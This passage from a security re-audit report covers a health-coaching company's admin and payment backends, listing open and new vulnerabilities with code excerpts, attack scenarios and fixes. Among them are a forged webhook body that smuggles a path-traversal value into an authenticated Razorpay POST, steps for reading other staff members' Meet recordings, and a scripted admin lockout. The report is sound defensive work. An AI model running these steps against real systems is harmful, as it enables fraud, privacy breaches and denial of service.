        AND NOT ${SALE_LOCKED_SQL()}   -- an approved sale is locked (2026-11-23)
```
`hc_data.status` stays `'paid'`. The coach then posts `/hc/appointments/<phone>/status {}`, and `admin.js:13155–13168` sets `hc_status='done'`. The `NOT SALE_LOCKED` guard passes because `hc_status` is NULL at that moment.

The result is:
- `LEAD_CONVERTED` (`admin.js:1389`) is true with no approval.
- The lead is now also `SALE_LOCKED` (done + paid + no `conv_pending`), so it is treated as an approved, locked sale.
- It is missing from **both** Converted Leads lists. `/conversions` "pending" needs `conv_pending`, and "approved" needs `conv_approved_at` (`admin.js:12975–12977`), so the approver never sees it.
- It is pushed to the "vsl paid" sheet (`lib/converted-sync.js:45,135` use the same rule).

The only side effect is that `payment_date` is dropped, so payment-dated counts skip it. Every all-time converted rule counts it.

**3. C2-3 — OPEN (unchanged)**

`admin.js:272` `/^\/wa\//` is in `STAFF_ALLOW`. `admin.js:13857`:
```js
    if (req.query?.mine && req.userId) { params.push(ownerIdsOf(req)); mineCond = `AND l.hc_user_id = ANY($${params.length}::int[])` }
```
The scope is opt-in only. `admin.js:13898–13906` (`/wa/messages/:waId`) has no ownership check, and neither does `admin.js:13911–13918` (`/wa/send`, which calls `sendSessionMessage(waId, text)` for any waId). `/wa/conversations` has no LIMIT (`admin.js:13858–13872`).

**4. C2-4 — OPEN (unchanged)**

`applyActAs` (`admin.js:197–225`) still sets `req.userId = id` on GET. None of `chat.js`, `queries.js`, `paysupport.js`, `meet.js` or `call-audit.js` mentions `actAsIds` or `actedBy` (grep is empty).

The GETs that write state are unchanged:
- `chat.js:265–267` updates `last_read_id`.
- `queries.js:155–157` sets `user_unread = 0`.
- `paysupport.js:242–243` sets `coach_unread`/`team_unread = 0`.

**5. C2-5 — OPEN (unchanged)**

There is no server page guard anywhere in admin.js. Examples:
- `admin.js:13037–13038`:
  ```js
  adminRouter.post('/conversions/approve', ah(async (req, res) => {
    if (req.role !== 'admin') return res.status(403).json({ error: 'admins only' })
  ```
- `/slots/seat/assign` (`admin.js:9804–9848`) has no role check.
- `/sheets` and `/sheets/sync` (`admin.js:13946–13975`) have no role check.
- `/batches/:code` DELETE (`admin.js:10415–10418`) is `req.role !== 'admin'` only.

New since 3e7a26d, the same pattern also covers `/conversions/approve` **of refund requests** (`admin.js:13081–13086`) and `/conversions/details`.

It still leaves no separation of duties: an elevated user can save Paid on any lead through `/complete` and then approve it through `/conversions/approve`.

**6. C2-6 — OPEN; impact grew, re-rate medium**

`admin.js:12049–12074` is unchanged in logic:
```js
  const day = _ymd(req.query?.date) // 'YYYY-MM-DD' or null → today
...
    `SELECT l.phone, l.name, l.appt_at, l.slot_date, l.slot_time, l.batch_code,
            l.paid, l.payment_status, l.funnel, l.landing_page_url,
            l.hc_status, l.hc_user_id, l.hc_data, l.converted, l.appt_round,
```
Since 22–25 Nov, `hc_data.onboard` holds:
- alternate phone
- email
- age
- **address**
- **medical history**
- profession
- and more (`ONBOARD_KEYS`, `admin.js:13005–13008`)

It also holds `hc_data.payments`, so any coach iterating `?date=` now harvests other coaches' patients' medical history and addresses.

**7. C2-7 — OPEN (low; still dead code)**

`payment.js:385–401` (`/verify`), `payment.js:408–443` (`/status/:phone` returning name, email and paymentId), `slots.js:157–165` and `slots.js:210–243` are all unchanged. None is mounted. `watiWebhook.js` (non-timing-safe `?token=` compare) is also unmounted.

**8. C2-8 — OPEN**

`storage.js:111–119` still stores `file.mimetype`. `storage.js:135–142` makes only `query`, `checkin` and `chat` private. Testimonials store kind `'report'` (`admin.js:10238`) and are served publicly by `/media/:id` with the uploader's MIME. `checkins.js:124` is still a client-MIME-only check.

**9. C2-9 — OPEN**

`admin.js:7220`:
```js
const setLeaveReqs = (list) => setSettingRaw('leave_requests', JSON.stringify(list.slice(0, 1000)))
```
`admin.js:7257` has the same unlocked read-modify-write: `const list = await getLeaveReqs(); list.unshift(rec); await setLeaveReqs(list)`.

**10. C2-10 — OPEN**

`push.js:26`:
```js
     ON CONFLICT (endpoint) DO UPDATE SET user_id = EXCLUDED.user_id, p256dh = EXCLUDED.p256dh, auth = EXCLUDED.auth,
```
`push.js:36` is `DELETE FROM push_subscriptions WHERE endpoint = $1`, with no owner check.

**11. C2-11 — OPEN**

`paysupport.js:183` is still only `if (req.userId == null) …`. There is no role check and no `hc_user_id` check before `INSERT INTO pay_support_requests` (`paysupport.js:199–202`).

---

### New findings

#### C-N26-1 — Any manager / team leader can make the Meet integration read any Workspace user's meeting recordings and transcripts — **medium**

**What's wrong**
- Google Meet runs on one service account with **domain-wide delegation** for the whole `myheathschool.net` Workspace. It acts "as" whatever email it is given.
- `PUT /meet/accounts/:userId` lets anyone whose `req.role==='admin'` link **any** address in that domain to **any** app user. That covers every elevated role (manager, assistant manager, team leader, staff "admin") and any user with the `users` page.
- The only check is that the email ends in the domain and the token exchange works.
- From then on the 10-minute `meet-recordings` job lists every conference **that mailbox hosted**:
  - The first pass of the server process looks back 30 days, later passes 2 days.
  - It saves the participants and leaves unmatched recordings for "the admin".
- The same roles can then:
  - read the unmatched list with participant names (`/meet/unmatched`),
  - file any recording under any lead (`/meet/recordings/:id/assign`), which copies the video from that mailbox's Drive into the company S3 bucket,
  - play it with its Google transcript on Sales → Audit (`/call-audit/hc/:id`) or `/meet/lead/:phone`.

**Code**

`admin-backend/src/routes/meet.js:26–32`:
```js
function isManager(req) {
  if (req.role === 'admin') return true
  const p = req.pages
  if (Array.isArray(p)) return p.includes('users')
  return Boolean(p && p.users && p.users.view)
}
const mustManage = (req, res, next) => (isManager(req) ? next() : res.status(403).json({ error: 'not allowed' }))
```

`meet.js:69–88` (abridged):
```js
meetRouter.put('/accounts/:userId', mustManage, ah(async (req, res) => {
  const id = Number(req.params.userId) || 0
...
  let ok
  try { ok = await checkAccount(raw) } catch (e) { return send(res, e) }
...
    `INSERT INTO meet_accounts (user_id, google_email, checked_at, updated_by, updated_at) VALUES ($1, $2, now(), $3, now())
```

`lib/google-meet.js:94–98`:
```js
export async function checkAccount(email) {
  const e = String(email || '').trim().toLowerCase()
  if (!/^[^@\s]+@[^@\s]+$/.test(e)) throw new MeetError('Enter a Google email address.', { status: 400 })
  if (!e.endsWith(`@${meetDomain()}`)) throw new MeetError(`Use the coach's @${meetDomain()} account — the app can only act for that Workspace.`, { status: 400 })
```

`lib/meet-recordings.js:254–258` and `159`:
```js
  const sinceIso = new Date(Date.now() - (lookedBackFar ? 2 : 30) * 24 * 3600 * 1000).toISOString()
  const { rows: accs } = await query(
    `SELECT a.user_id, a.google_email, u.name AS coach_name
       FROM meet_accounts a JOIN users u ON u.id = a.user_id
...
  const confs = await listConferences(acc.google_email, sinceIso)
```

`meet.js:174–183`:
```js
meetRouter.post('/recordings/:id/assign', mustManage, ah(async (req, res) => {
  const id = Number(req.params.id) || 0
  const lead = await leadOf(String(req.body?.phone || ''))
...
    `UPDATE meet_recordings SET lead_phone = $2, match_kind = 'manual', updated_at = now()
      WHERE id = $1 AND status IN ('unmatched','failed') RETURNING id`, [id, lead.phone])
  copyRecording(id).catch(() => {})          // the copy takes minutes for a long call
```

**Scenario**
1. A team leader with no Users or Audit grant calls `PUT /api/admin/meet/accounts/<any user id> {"email":"director@myheathschool.net"}`.
2. Within 10 minutes, `GET /api/admin/meet/unmatched` lists the director's recorded meetings, with start and end times and who attended.
3. For each one they call `POST /api/admin/meet/recordings/<id>/assign {"phone":"<any lead>"}`.
4. They watch it, with the transcript, on Sales → Audit (`/call-audit/hc/<id>`, for anyone with the Sales grant) or through the lead's Meet panel.

The private recordings also stay in S3 for 90 days. A forged manager token (C1, if the secret is still short) gives the same reach.

**Fix**
- Make Meet account linking super-admin only (`superAdminOnly`).
- Keep an allow-list of linkable addresses, or require that the address matches the user's own email in `users`.
- Allow linking only to `role='health_coach'` users.
- In Google Admin, restrict the delegation (or the service account's scopes) to a coaches-only OU.
- Audit-log every link change.
- Make `/meet/unmatched` and `/meet/recordings/:id/assign` super-admin or Audit-grant only.

#### C-N26-2 — The "EMI denied" approval block can be cleared by the coach it is meant to stop (or by any staff member) — **medium**

**What's wrong**
- Since 23 Nov, `/conversions/approve` refuses a new EMI sale **only when the latest Pay Support request for that phone is `denied`**.
- A coach can flip that latest status back to `pending` by re-sending "Send for verification" with any changed detail. One request is kept per lead per coach, and a change resets it to pending.
- Any other staff member can also post a newer request for the same phone (C2-11). It becomes the latest row and reads `pending`.
- The manager's select-all approve then approves the denied EMI. The Converted Leads list shows `emi_check: pending`, not denied.

**Code**

`admin.js:13052–13062`:
```js
  if (await hasPaySupport()) {
    const { rows: d } = await query(
      `SELECT DISTINCT ON (lead_phone) lead_phone, status FROM pay_support_requests
        WHERE lead_phone = ANY($1::text[]) ORDER BY lead_phone, created_at DESC`, [phones])
    for (const x of d) if (x.status === 'denied') denied.add(x.lead_phone)
  }
  for (const r of list) {
    // A new EMI sale whose EMI the Payment Helper DENIED isn't approved (2026-11-23).
    if (String(r.hc_data?.conv_pending) === 'true' && String(r.hc_data?.payment_mode || '').toLowerCase() === 'emi' && denied.has(r.phone)) {
      blocked.push(r.phone); continue
    }
```

`paysupport.js:193–196`:
```js
    const changed = open.emi_provider !== d.provider || open.paid_amount !== d.amount || open.payment_date !== d.paymentDate
    await query(`UPDATE pay_support_requests SET emi_provider = $2, paid_amount = $3, payment_date = $4, lead_name = $5,
                   status = CASE WHEN $6 THEN 'pending' ELSE status END, live_at = now(), closed_at = NULL WHERE id = $1`,
```

**Scenario**
1. The Payment Helper taps "EMI denied" on a coach's ₹30,000 EMI sale.
2. The coach sends for verification again with amount `30001`. The request is `pending` again.
3. That evening a manager bulk-approves Converted Leads. This lead is no longer in `blocked`, so it is approved, counted, locked, and sent to the converted API and sheet.

**Fix**
- Block on "any card on any request for this phone was denied and no later card was approved". The `pay_support_messages` cards carry `v_status`.
- Better still, block on "the latest decision made by the Pay Support team". A coach's re-send must not count as a decision.
- Restrict `POST /pay-support` to the lead's own coach (fix C2-11).
- Make approval of a `payment_mode='emi'` sale require an explicit `approved` decision, not just "not denied".

#### C-N26-3 — Coach form accepts any status string; status "refunded" self-locks a lead and puts unvalidated payment rows on Accounts — **low**

**What's wrong**
- `/hc/appointments/:phone/complete` stores `status: s(b.status)` with no allow-list.
- Payment validation (amount ≥ ₹100, no future date, Paid via, onboarding details) runs only when the status is exactly `'paid'`.
- If a coach saves their own lead with `status:"refunded"` and arbitrary `paidAmount`/`paymentDate`:
  - The lead becomes `SALE_LOCKED`, so the coach and other staff can no longer change it, mark a no-show, or revert it.
  - It skips the 23 Nov refund-request approval flow.
  - It shows on Accounts → payments (`lower(status) IN ('paid','refunded')`) with an unvalidated amount and date, which can be in the future.
- It does not count as converted (`LEAD_CONVERTED` needs `'paid'`), so the money impact is limited to report integrity.

**Code**

`admin.js:12822`:
```js
    status: s(b.status),           // follow up | paid
```

`admin.js:12911`:
```js
const SALE_LOCKED_SQL = (p = '') => `(${p}hc_status = 'done' AND lower(COALESCE(${p}hc_data->>'status','')) IN ('paid','refunded') AND COALESCE(${p}hc_data->>'conv_pending','') <> 'true')`
```

`tagmango-pages.js:109`:
```js
       WHERE l.hc_status = 'done' AND lower(COALESCE(l.hc_data->>'status','')) IN ('paid','refunded')
```

**Scenario:** a coach posts `{showup:true,status:"refunded",paidAmount:"95000",paymentDate:"2027-01-01"}` for one of their leads. Accounts → Payments then shows a ₹95,000 entry, and the lead cannot be edited again without a DB fix.

**Fix:** allow-list `status` to the form's values (`'paid'`, `'follow up'`, `'not paid'`, and `''`). Refunds already use `/hc/refund`, so reject `'refunded'` from `/complete`. Lower-case the value before comparing and storing.

---

### Not security, found in passing (functional)
- `POST /hc-live` (`admin.js:11145`) is not in `STAFF_ALLOW`, so health coaches get 403 and the Sales Board "Live now" card can never fill from a coach's form.
- `GET /rb-vsl/leaderboard` is not in `RB_VIEWER_ALLOW` (`admin.js:342`, which has only `/^\/rb-vsl$/`), so the RB viewer role gets 403 on the leaderboard.
- `sdFunnelDaysCache` (`admin.js:11250`) is keyed by the requested funnel list and never evicted. Elevated users only, so it is a minor memory growth.

### Areas checked with no issue
- **SQL injection, whole range and all routers:**
  - Every dynamic fragment is either a fixed literal from an allow-list (`tierSql`, `PAY_SQL`, `BUCKET_SQL`, `STAGE_SQL`, `OV`, `METRIC_PRED`, `LIST_COLS`, `TIER_KEYS`, `MEGA_LEVELS`, `AF_KINDS`, `SDL_PAY`) or a numeric coercion.
  - User strings are bound parameters, including the new `/sales-dashboard/funnels` (`b(v)`), `/sales-today-extras`, `/hc/appointments?ovStatus`, call-audit `searchArgs`, the rb-vsl date params, and tagmango `tail`.
  - `queries.js:253` inlines only `Number(...)` after a digit regex.
- **call-audit.js:** a router-wide `canSee` gate (super admin, Sales, or Sales → Audit); setters and coaches are already stopped by `STAFF_ALLOW`. `playUrl` passes only `https?://` URLs. Recording links are short-lived S3 signatures (3 h).
- **rb-vsl.js:** aggregates only. The `rb_viewer` and page-grant check is correct. No lead-level data.
- **tagmango-pages.js:** a `canPage('accounts'|'operations')` guard on every route. `role !== 'admin'` excludes staff and act-as. `/accounts/check` normalises `tail` to 10 digits.
- **meet.js lead routes:** `mayTouch` limits coaches to their own leads (`lead.hc_user_id === req.userId`). Own-link is verified against the coach's own Google account via `getSpace`. Only `/meet/lead/...` is in `STAFF_ALLOW`.
- **report-sheet.js:** needs a `vsl_rpt_` prefix **and** a hash match on an unrevoked `api_keys` row. Dates are validated. The output is aggregates. `POST /api-keys` never mints `vsl_rpt_` (no prefix argument), so the key can only be created in code.
- **Chat:** a membership check on every room, file and voice route. Group-admin checks hold. Voice relay is limited to shared 1:1 rooms.
- **Queries:** author-only reads, and a developer gate (`canViewAudit`) on desk routes.
- **Pay Support:** a coach sees only their own requests; the team routes check the Sales or Pay Support grant.
- **Checkins:** writes are always the caller's own. Selfies are served only to their owner or an admin. Private kinds are refused by public `/media`.
- **Coach routes:**
  - `coachOwns` on `/detail` and `/complete`.
  - `/hc/grab` claims exclusively and requires `hc_sends`.
  - `/hc/release` and `/hc/refund` are scoped to the caller's own leads.
  - The refund amount is capped at the amount paid, and a refund is now a request that waits for approval.
  - The approved-sale lock in `/complete` keeps approved payment entries immutable.
- **Conversion approve/reject:** idempotent selection by `conv_pending`/`inst_pending`/`refund_pending`. Onboarding details are cleaned to fixed keys and lengths.
- **Lead uploads:** 10 MB cap, extension check, funnel allow-list (`Object.hasOwn(UPLOAD_FUNNELS…)`), and the download uses `Content-Disposition: attachment`.
- **API-key management:** super-admin only (`superAdminOnly` excludes managers).
- **Tactical meetings / explanations / tasks / target alerts:** a staff member's id is always forced to their own.
- **Leave requests:** a staff member reads only their own (`ownerIdsOf`).
- **No credentials** found in any file read. Only environment-variable names appear (`GOOGLE_MEET_SA_FILE`/`_JSON`, `TELEGRAM_BOT_TOKEN`, `META_ACCESS_TOKEN`).

---

## B-D. D — Public funnel backends

## D — Public funnel backends (re-audit, 26 Nov 2026, main 652b437)

Processes: funnel-backend :8801 (`vsl-funnel-api`), funnel2-backend :8804 (`vsl-funnel2-api`), 199-funnel-backend :8803 (`vsl-consult-api`). All internet-facing, no login, one shared Postgres (`leads`, `payments`, `slots`, `media`, `settings`).

Clone audited: `scratchpad/audit-main` at 652b437. Line numbers are 199-funnel-backend unless another backend is named.

**Headline:** none of the payment code changed since 3e7a26d. `routes/payment.js` and `lib/razorpay.js` are byte-for-byte the same as the audited version in all three backends (`git diff --stat 3e7a26d main` lists no change to either). So C2 (code side), C3, H1 and H2 are all still **OPEN**.

The only changes in this area since the last audit are:
- the SPL Webinar default price (₹1 to ₹199);
- a new SPL `/admin` router (`routes/splAdmin.js`, mounted on :8803);
- the schema-guard hook in `db.js`;
- regenerated `db/schema.sql` files, which the runtime never runs.

The "test-checkout skip" (`notTestLp`, 4fef125) touches only admin-backend and admin-frontend. Nothing in the funnel backends changed for it.

---

### Files read

**199-funnel-backend/src (reference copy, every line read):**
- index.js, config.js, db.js
- lib/ah.js, drip.js, funnel.js, google-sheets.js, holds.js, meta-capi.js, razorpay.js, reminders.js, schema-guard.js (new), settings.js, spl-webinar.js, storage.js, wati.js, whapi.js
- routes/leads.js, payment.js, slots.js, watiWebhook.js, splAdmin.js (new, 215 lines), admin.js (1160 lines; dead code, unchanged)

**funnel-backend/src and funnel2-backend/src:** each file was compared with `cmp` / `diff` (`--strip-trailing-cr` where needed, because funnel-backend's google-sheets.js has CRLF line endings) against the 199 copy, and every differing part was read.
- **Identical to 199:** db.js, lib/ah.js, drip.js, funnel.js, holds.js, reminders.js, schema-guard.js, settings.js, storage.js, wati.js, whapi.js, meta-capi.js (funnel-backend only), routes/slots.js, watiWebhook.js, admin.js.
- **Differ:**
  - index.js: no splAdmin mount.
  - config.js: funnel-backend has `funnelTag` / `sheets50mhsUrl`; funnel2 has no meta block or squeeze/SPL prices.
  - lib/razorpay.js: no host pricing; the `notes.funnel` tag is `config.funnelTag` in funnel-backend and absent in funnel2. capture, orderHasCapturedPayment, recentCapturedPaymentForPhone, paymentContact, orderPaymentContact and verifyPayment are identical.
  - lib/google-sheets.js: both funnel copies are read fully (shared vsl-crm sheet, plus the 50mhs sheet in funnel-backend).
  - routes/payment.js: both read fully (webhook ownership gate differs; the rest is the same logic).
  - routes/leads.js: funnel-backend has no visitor_id or SPL check; funnel2 has no CAPI or `/time`.
- funnel2 has no meta-capi.js; neither funnel copy has spl-webinar.js or splAdmin.js.

**Deploy:**
- deploy/nginx/1to1consult.myhealthschool.in.conf, the only funnel nginx file in the repo. The consult.doctorfarmer.org, doctorfarmer.org and squeeze-site configs are not in the repo, so they were not checked.
- .github/workflows/deploy.yml and deploy-staging.yml: lines touching the funnel processes.
- 199-funnel-backend/package.json.

**Commits checked:** `git log 3e7a26d..main -- funnel-backend funnel2-backend 199-funnel-backend deploy/nginx` = 679f04a (SPL admin), 6c2a097 (SPL ₹199), 7efea32 (schema guard / schema.sql).

**Secrets:** no credentials found in any funnel `src/`, and there are no `.env` files in the clone.

---

### Prior findings re-check

| ID | Old sev | Status | Evidence (current code) |
|---|---|---|---|
| **C2** (webhook secret empty → signature skipped; V1 "FUN-4") | critical | **OPEN (code still fails open)** | See C2 detail below. Whether prod `.env` now has a secret could not be checked (no prod access). |
| **C3** / FUN-1 (order id path traversal into Razorpay) | critical | **OPEN** | See C3 detail below. |
| **H1** / FUN-2 (`/verify` not bound to phone or amount) | high | **OPEN** | See H1 detail below. |
| **H2** / MEDIA-1 (`/media/:id` serves private staff files) | high | **OPEN** | See H2 detail below. |
| FUN-3 (`/status/:phone` leaks name, e-mail, payment id) | medium | **OPEN** | payment.js:553-560: `if (settled) { return res.json({ paid: true, ... name: lead.name, email: lead.email \|\| null, mobile: phone, paymentId: lead.rzp_payment_id \|\| null,` (funnel-backend :526-531, funnel2 :490-495). |
| FUN-4 (payment checks fail open when Razorpay env missing) | medium | **OPEN** | config.js:45 `mode: process.env.RAZORPAY_MODE \|\| 'mock', // 'mock' \| 'live'`; razorpay.js:211 `if (mode === 'mock' \|\| !keySecret) return true`; :219 `export const isMock = () => mode === 'mock' \|\| !keyId \|\| !keySecret`. No startup check exists for the Razorpay values (only `requireAdminToken()`). |
| FUN-5 (no rate limit; requests amplify into sheet rewrites, CAPI, WATI) | medium | **OPEN** | See FUN-5 detail below. |
| FUN-6 (phone-keyed writes let anyone change someone else's lead) | medium | **OPEN** | leads.js:109 `ON CONFLICT (phone) DO UPDATE SET name = EXCLUDED.name,` and :113 `funnel = EXCLUDED.funnel,`. slots.js:117 and payment.js:459 still only `replace(/\D/g, '')`; there is no `normalizePhone` and no per-session token. |
| FUN-7 (WATI webhook auth optional, token in URL, `!==` compare) | medium / low | **OPEN (code)** | watiWebhook.js:10-11 `const expected = config.wati.webhookToken` / `if (expected && String(req.query.token \|\| '') !== expected) {`. Live exposure depends on `WATI_WEBHOOK_TOKEN`, which could not be checked. |
| FUN-8 (host-dependent price; SPL default ₹1) | low | **PARTIAL** | See FUN-8 detail below. |
| FUN-9 (`verifyPayment` uses `===`) | low | **OPEN** | razorpay.js:216 `return expected === signature` (funnel-backend :199, funnel2 :195). |
| FUN-10 (dead 1,160-line admin.js; funnels still require `ADMIN_TOKEN`) | low | **OPEN, and now harder to close** | See FUN-10 detail below. |
| FUN-11 (`/order` returns raw upstream error) | low | **OPEN** | payment.js:482 `res.status(502).json({ error: e.message })` (funnel-backend :469, funnel2 :433). razorpay.js:57 builds that message from Razorpay's error description. |
| FUN-12 (webhook dedup keyed only on payment id) | low | **OPEN** | payment.js:385 `const eventId = payment?.id \|\| refund?.id \|\| \`evt_${type}\``. A failed capture still returns 200 and keeps the row (:284-287; funnel-backend :284, funnel2 :260). |

**Counts:** OPEN 13 (C2, C3, H1, H2, FUN-3, FUN-4, FUN-5, FUN-6, FUN-7, FUN-9, FUN-10, FUN-11, FUN-12) · PARTIAL 1 (FUN-8) · FIXED 0.

#### C2 detail
The code is unchanged in all three backends:
- payment.js:364-365
  ```js
  // 1. Verify signature (timing-safe). Skipped only when no secret is set (dev).
  if (secret) {
  ```
  The same block is at funnel-backend :345 and funnel2 :321.
- config.js:48 `webhookSecret: process.env.RAZORPAY_WEBHOOK_SECRET || '',` (funnel-backend :53, funnel2 :48).
- There is no startup check and no `NODE_ENV` check.
- `handlePaymentCaptured` (:266-273) still confirms straight from the posted payload, with no re-fetch from Razorpay.
- `resolveLeadPhone` (:216-221) still trusts `payment.notes.phone` first.

So with an empty secret it **still fails open**. The same forged-capture and forged-refund steps from the last audit work unchanged:
- 199: `notes.funnel:'199'`;
- funnel-backend: `notes.funnel:'199b'`, or amount < 19900;
- funnel2: amount < 19900.

#### C3 detail
- payment.js:515 `const orderId = String(req.query.order || '')`
- :569 `const found = await orderHasCapturedPayment(orderId || lead.rzp_order_id)`
- razorpay.js:99-101
  ```js
    if (isMock() || !orderId || String(orderId).startsWith('mock_')) return null
    const auth = Buffer.from(`${keyId}:${keySecret}`).toString('base64')
    const res = await fetch(`https://api.razorpay.com/v1/orders/${orderId}/payments`, {
  ```
- In the other two backends: funnel-backend payment.js :502/:541 and razorpay.js :84; funnel2 payment.js :466/:505 and razorpay.js :80.
- There is still no format check and no `payment.order_id === orderId` check.
- The response still returns `email`, `paymentId` and `amount` (:599-603).

#### H1 detail
- payment.js:496-500
  ```js
      const valid = isMock() ? true : verifyPayment({ orderId, paymentId, signature })
      if (!valid) return res.status(400).json({ error: 'payment verification failed' })

      // popup path: the payer's contact is the number they registered with
      const r = await confirmPaidLead(phone, slotId, paymentId || null, phone, null, null, orderId || null)
  ```
  (funnel-backend :483-487, funnel2 :447-451)
- There is no `submissions` or `leads.rzp_order_id` lookup for `phone`, and no amount check.
- `amountRupees` still falls back to `config.razorpay.pricePaise` (:86).

**What changed:**
- The SPL default price is now ₹199 (config.js:60 `splWebinarPricePaise: Number(process.env.SPL_WEBINAR_PRICE_PAISE) || 19900,`), so the ₹1 SPL order is gone *by default*.
- The ₹1 path still exists whenever `SQUEEZE_TEST_PRICE_PAISE` is set (razorpay.js:20 `if (squeezeTestPricePaise > 0 && squeezeTestHosts.includes(h)) return squeezeTestPricePaise`). Prod env could not be checked.
- Either way, **one** real payment of any amount on the shared Razorpay account still marks an unlimited number of phones paid.

#### H2 detail
- 199 index.js:37 `app.get('/media/:id', ah(serveMedia))` (funnel-backend and funnel2 :36).
- storage.js:131 (identical in all three):
  ```js
    const meta = await query(`SELECT mimetype, s3_key, octet_length(data) AS size FROM media WHERE id = $1`, [id])
  ```
  There is no `kind` filter. Admin's copy has `PRIVATE_KINDS` (admin-backend/src/lib/storage.js:135,142), but the funnel copies were never updated.
- Private kinds are still written into the shared table, from paysupport.js:41, checkins.js:135/173, queries.js:49 and chat.js:44.
- nginx still proxies `/media` (1to1consult conf:29 `location ~ ^/(api|media|uploads)/ {`).

#### FUN-5 detail
- leads.js:145 `syncLeadsToSheetSafe() // keep the linked Google Sheet live (fire-and-forget)`. It runs on every `POST /api/leads` with no debounce, and also on every `/order` in funnel-backend (:464).
- In funnel-backend, `syncLeadsToSheet` re-reads nearly the whole `leads` table (google-sheets.js:173-190) per call.
- leads.js:152-163 sends a `PaymentStarted` CAPI event per POST.
- slots.js:246-251 `/free-confirm` sends a WATI template to any digit string that holds a free-funnel seat.
- holds.js:33 sends the rescue WhatsApp to expired holders.
- There is no limiter anywhere, and the nginx conf has no `limit_req`.

#### FUN-8 detail
**Closed:** the ₹1 default. config.js:60 is now `splWebinarPricePaise: Number(process.env.SPL_WEBINAR_PRICE_PAISE) || 19900,`.

**Still open:**
- The price is still chosen from the client-controlled `Host` header (payment.js:464 `const order = await createOrder(phone, orderPricePaise(req.headers.host))`).
- `SQUEEZE_TEST_PRICE_PAISE` can still make it ₹1 (razorpay.js:20).
- The order amount is still not stored on `submissions`, and nothing checks it later, so a cheap order still counts as a full ₹199 paid lead.
- A typo in `SPL_WEBINAR_PRICE_PAISE` (for example `100`) silently re-opens the ₹1 path. There is no fail-loud check.

#### FUN-10 detail
- routes/admin.js is unchanged and still not imported by any index.js (`grep` finds no `adminRouter` or `staffLogin` import).
- config.js:102 `adminToken: requireAdminToken(),` is still there in all three.
- **New:** 199's `splAdmin.js:38` now *uses* `config.adminToken` as signing-key material. Simply deleting `adminToken` from the 199 config (the old fix) would now break SPL admin login. See D-N26-3.

---

### New findings

#### D-N26-1 — Forged `payment.authorized` webhook puts an attacker-chosen string into a live-key Razorpay **POST** path
**Severity: medium.** It depends on C2 still being open. All three backends are affected.

**Description.** With the webhook secret empty (C2), `payment.id` in the posted body is attacker-controlled. For `payment.authorized` events it is pasted, unvalidated, into the path of a server-side `POST` to Razorpay that carries the live key id and key secret. It works like C3, but for a write call instead of a read.

The last audit's "SSRF: webhook-supplied payment ids come from signed payloads" holds only when the secret is set. The code does not enforce that.

**Code.**
- 199-funnel-backend/src/routes/payment.js:282-287 (funnel-backend :282-287, funnel2 :258-263):
  ```js
  async function handlePaymentAuthorized(payment, event) {
    if (!payment?.id) return
    const ok = await capturePayment(payment.id, payment.amount, payment.currency || 'INR')
    // eslint-disable-next-line no-console
    console.log(`[webhook] authorized ${payment.id} → capture ${ok ? 'ok' : 'FAILED'}`)
    if (ok) await handlePaymentCaptured({ ...payment, status: 'captured' }, event)
  ```
- 199-funnel-backend/src/lib/razorpay.js:71-79 (funnel-backend :55-61, funnel2 :51-57):
  ```js
  export async function capturePayment(paymentId, amountPaise, currency = 'INR') {
    if (isMock() || !paymentId) return false
    const auth = Buffer.from(`${keyId}:${keySecret}`).toString('base64')
    const res = await fetch(`https://api.razorpay.com/v1/payments/${paymentId}/capture`, {
      method: 'POST',
      headers: { Authorization: `Basic ${auth}`, 'Content-Type': 'application/json' },
      body: JSON.stringify({ amount: amountPaise, currency }),
    })
  ```

**Trigger.**
1. Send `POST /api/payment/webhook` with this body:
   ```json
   {"event":"payment.authorized","payload":{"payment":{"entity":{"id":"pay_<real id>/refund#","amount":19900,"currency":"INR","notes":{"funnel":"199"}}}}}
   ```
2. Node's `fetch` resolves the URL to `POST https://api.razorpay.com/v1/payments/pay_<real id>/refund`. The `#/capture` tail becomes a fragment, which is never sent.
3. The body is `{"amount":19900,"currency":"INR"}`, sent with the live key.

With `../../<path>#`, the attacker can POST `{amount,currency}` to any Razorpay v1 path.

**Realistic impact.**
- The worst case is a refund of a real customer's payment. **I could not confirm it works.** Razorpay's refund API documents only `amount/speed/notes/receipt`, and Razorpay normally rejects unknown body fields ("… is/are not required and should not be sent"). `currency` is always sent (`payment.currency || 'INR'`).
- Endpoints that do accept exactly `{amount,currency}`, such as `POST /v1/orders`, only create harmless orders.
- The response body never reaches the attacker. Only the `ok` boolean drives the follow-up, and the attacker's forged capture already achieves that via C2.

This is rated medium, not high, for those reasons. It still lets an anonymous caller make the server issue authenticated money-API writes. It would become high if any Razorpay POST path takes `{amount,currency}` and moves money.

**Fix.**
- Close C2 first: fail closed when the secret is empty.
- In `capturePayment`, `paymentContact` and `orderHasCapturedPayment`, validate ids with `/^pay_[A-Za-z0-9]{14}$/` and `/^order_[A-Za-z0-9]{14}$/` before use, and `encodeURIComponent` every id placed in a URL path.
- In `handlePaymentAuthorized`, re-fetch `GET /v1/payments/{id}` and use Razorpay's own `amount/currency/order_id/notes`, never the posted ones.

#### D-N26-2 — SPL `/admin` login lockout is global (keyed on nginx's address), so anyone can lock the real admin out indefinitely
**Severity: low.** 199-funnel-backend only. New in 679f04a.

**Description.** The brute-force guard keys on `req.ip`. No backend calls `app.set('trust proxy', …)`; `grep -rn "trust proxy"` across the three `src/` trees finds nothing. Behind nginx, `req.ip` is therefore always the loopback address of the nginx hop, so every visitor on the internet shares one counter.

**Code.** 199-funnel-backend/src/routes/splAdmin.js:60-70 and :124-132:
```js
const fails = new Map()
function tooManyFails(ip) {
  const f = fails.get(ip)
  if (!f || f.until < Date.now()) return false
  return f.count >= 10
}
```
```js
splAdminRouter.post('/login', ah(async (req, res) => {
  const ip = req.ip || 'unknown'
  if (!passwordHash()) return res.status(503).json({ error: 'admin password not configured' })
  if (tooManyFails(ip)) return res.status(429).json({ error: 'Too many attempts. Try again in 15 minutes.' })
  if (!checkPassword(req.body?.password)) {
    noteFail(ip)
    return res.status(401).json({ error: 'Wrong password.' })
  }
  fails.delete(ip)
```

**Trigger.** A script sends 10 wrong passwords to `POST https://1to1consult.myhealthschool.in/api/spl-admin/login` (or any host proxied to :8803) and repeats when the window ends. The SPL admin then gets `429` every time and cannot update the appointments box.

A side effect, which is good: the global cap also limits password guessing to about 10 per 15 minutes for the whole internet. So brute force is not a concern here; only availability is.

**Fix.**
- Set `app.set('trust proxy', 'loopback')` in index.js, so `req.ip` becomes the real client address from the nginx-appended `X-Forwarded-For`.
